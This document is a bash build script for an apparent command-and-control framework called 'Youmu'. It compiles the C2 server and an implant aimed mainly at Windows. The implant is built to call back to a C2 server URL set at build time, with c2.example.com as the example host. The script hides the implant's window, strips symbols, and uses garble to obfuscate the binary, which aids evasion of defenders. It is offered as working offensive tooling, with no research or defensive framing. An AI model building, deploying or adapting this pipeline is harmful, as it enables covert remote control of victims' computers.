#!/bin/bash
# Build script for Youmu C2 framework
# Supports garble obfuscation, cross-compilation, and multiple output formats

set -e

MODULE="youmu"
BUILD_DIR="build"
LDFLAGS="-s -w -trimpath"

# Server URL and RSA public key (injected at compile time)
SERVER_URL="${SERVER_URL:-http://127.0.0.1:8443}"
PUBKEY="${PUBKEY:-}"

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

log() { echo -e "${GREEN}[*]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
err() { echo -e "${RED}[x]${NC} $1"; }

# Check if garble is installed
check_garble() {
    if command -v garble &> /dev/null; then
        return 0
    fi
    return 1
}

# Build server
build_server() {
    local os="${1:-linux}"
    local arch="${2:-amd64}"
    local output="${BUILD_DIR}/server-${os}-${arch}"
    
    if [ "$os" = "windows" ]; then
        output="${output}.exe"
    fi

    log "Building server for ${os}/${arch}..."
    
    GOOS="$os" GOARCH="$arch" go build \
        -ldflags "$LDFLAGS" \
        -o "$output" \
        ./cmd/server/

    log "Server built: $output"
}

# Build youmu (implant) - standard
build_youmu() {
    local os="${1:-windows}"
    local arch="${2:-amd64}"
    local output="${BUILD_DIR}/youmu-${os}-${arch}"
    
    if [ "$os" = "windows" ]; then
        output="${output}.exe"
        LDFLAGS_WIN="${LDFLAGS} -H windowsgui"
    else
        LDFLAGS_WIN="$LDFLAGS"
    fi

    log "Building youmu for ${os}/${arch} (standard)..."
    
    GOOS="$os" GOARCH="$arch" go build \
        -ldflags "${LDFLAGS_WIN} \
            -X ${MODULE}/pkg/youmu.BuildServerURL=${SERVER_URL} \
            -X ${MODULE}/pkg/youmu.BuildRSAPublicKey=${PUBKEY}" \
        -o "$output" \
        ./cmd/youmu/

    log "Youmu built: $output ($(du -h "$output" | cut -f1))"
}

# Build youmu with garble obfuscation
build_youmu_obfuscated() {
    local os="${1:-windows}"
    local arch="${2:-amd64}"
    local output="${BUILD_DIR}/youmu-${os}-${arch}-obf"
    
    if [ "$os" = "windows" ]; then
        output="${output}.exe"
        LDFLAGS_WIN="${LDFLAGS} -H windowsgui"
    else
        LDFLAGS_WIN="$LDFLAGS"
    fi

    if ! check_garble; then
        err "garble not found; install it manually before running obfuscated builds"
        return 1
    fi

    log "Building youmu for ${os}/${arch} (garble obfuscated)..."
    
    GOOS="$os" GOARCH="$arch" garble -tiny -literals \
        -ldflags "${LDFLAGS_WIN} \
            -X ${MODULE}/pkg/youmu.BuildServerURL=${SERVER_URL} \
            -X ${MODULE}/pkg/youmu.BuildRSAPublicKey=${PUBKEY}" \
        -o "$output" \
        ./cmd/youmu/

    log "Youmu (obfuscated) built: $output ($(du -h "$output" | cut -f1))"
}

# Build all targets
build_all() {
    mkdir -p "$BUILD_DIR"
    
    # Server (Linux)
    build_server linux amd64
    
    # Youmu (Windows - primary target)
    build_youmu windows amd64
    if check_garble; then
        build_youmu_obfuscated windows amd64
    else
        warn "Skipping obfuscated build; garble is not installed"
    fi
    
    # Youmu (Linux - for testing)
    build_youmu linux amd64
    
    # Youmu (macOS)
    build_youmu darwin amd64
    build_youmu darwin arm64
    
    log "All builds complete!"
    ls -lh "$BUILD_DIR/"
}

# Clean build artifacts
clean() {
    rm -rf "$BUILD_DIR"
    log "Cleaned build directory"
}

# Generate RSA key pair
gen_keys() {
    local key_dir="${1:-keys}"
    mkdir -p "$key_dir"
    
    log "Generating RSA-2048 key pair..."
    
    # Use Go to generate keys
    go run -ldflags "$LDFLAGS" ./cmd/server/ -gen-keys -key-dir "$key_dir"
    
    log "Keys generated in $key_dir/"
}

# Show usage
usage() {
    echo "Usage: $0 <command> [options]"
    echo ""
    echo "Commands:"
    echo "  all                  Build all targets"
    echo "  server [os] [arch]   Build server"
    echo "  youmu [os] [arch]    Build youmu (standard)"
    echo "  obf [os] [arch]      Build youmu (garble obfuscated)"
    echo "  clean                Clean build artifacts"
    echo "  keys [dir]           Generate RSA key pair"
    echo ""
    echo "Environment:"
    echo "  SERVER_URL           C2 server URL (default: http://127.0.0.1:8443)"
    echo "  PUBKEY               RSA public key (PEM, base64)"
    echo ""
    echo "Examples:"
    echo "  SERVER_URL=https://c2.example.com:443 PUBKEY='MIIB...' $0 obf windows amd64"
    echo "  $0 all"
}

# Main
case "${1:-}" in
    all)
        build_all
        ;;
    server)
        build_server "${2:-linux}" "${3:-amd64}"
        ;;
    youmu)
        build_youmu "${2:-windows}" "${3:-amd64}"
        ;;
    obf)
        build_youmu_obfuscated "${2:-windows}" "${3:-amd64}"
        ;;
    clean)
        clean
        ;;
    keys)
        gen_keys "${2:-keys}"
        ;;
    *)
        usage
        ;;
esac
